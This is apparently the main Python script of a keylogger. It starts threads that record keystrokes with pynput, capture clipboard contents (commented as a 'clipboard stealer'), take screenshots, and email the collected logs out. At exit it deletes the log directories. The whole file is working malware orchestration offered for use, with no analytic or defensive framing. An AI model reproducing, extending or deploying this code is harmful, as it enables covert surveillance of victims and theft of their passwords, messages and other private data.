import threading, atexit, sys
from onpress import log_onpress_loop
from clipboard import log_clipboard_loop
from screencapture import take_screencapture_loop
from emaillog import deliver_logs_loop, delete_dir
from pynput import keyboard

# Parameters
from param import ONPRESS_CHECKER, CLIPBOARD_CHECKER, SCREEN_CAPTURE

# At exit, deletes all the working directories containing logs
atexit.register(delete_dir)

# Check that one mode of operation is selected
if not (ONPRESS_CHECKER or CLIPBOARD_CHECKER or SCREEN_CAPTURE):
    print("Please select one mode of operation for the keylogger")
    sys.exit()

# Start emailer. This thread also sets up each main folder, so it must be initialised first
delivery_thread = threading.Thread(target=deliver_logs_loop)
delivery_thread.start()

# Start onpress keylogger
if ONPRESS_CHECKER:
    onpress_listener = keyboard.Listener(on_press=log_onpress_loop)
    onpress_listener.start()

# Start clipboard stealer
if CLIPBOARD_CHECKER:
    clipboard_thread = threading.Thread(target=log_clipboard_loop)
    clipboard_thread.start()

# Start screencapture stealer
if SCREEN_CAPTURE:
    screen_thread = threading.Thread(target=take_screencapture_loop)
    screen_thread.start()

# Start the threads and listener
if ONPRESS_CHECKER:
    onpress_listener.join()
if CLIPBOARD_CHECKER:
    clipboard_thread.join()
if SCREEN_CAPTURE:
    screen_thread.join()
delivery_thread.join()

# activity_thread.join()